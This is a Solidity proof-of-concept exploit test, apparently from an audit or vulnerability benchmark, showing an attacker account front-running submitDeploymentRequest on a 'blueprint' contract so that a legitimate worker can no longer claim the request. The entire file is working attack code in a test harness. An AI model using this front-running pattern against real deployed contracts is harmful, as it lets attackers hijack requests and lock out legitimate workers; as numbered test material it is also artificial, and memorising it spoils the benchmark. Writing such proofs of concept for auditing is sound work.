// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L15_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address victimWorker = address(0xCAFE);
        address attacker = address(0xBAD);

        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");

        bytes32 req1 = _createRequest(user, pid1);
        bytes32 req2 = _createRequest(user, pid2);

        // Before attack: a legitimate worker can claim a fresh request.
        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(victimWorker);
        bool okBefore = _probe("worker_claim", address(blueprint), data1);
        assertTrue(okBefore, "legitimate claim should succeed before attack");

        // Attack: malicious worker front-runs and claims the second request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: legitimate worker cannot claim the fresh second request.
        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(victimWorker);
        bool okAfter = _probe("worker_claim", address(blueprint), data2);
        assertFalse(okAfter, "legitimate claim should be blocked after attacker claim");
    }
}
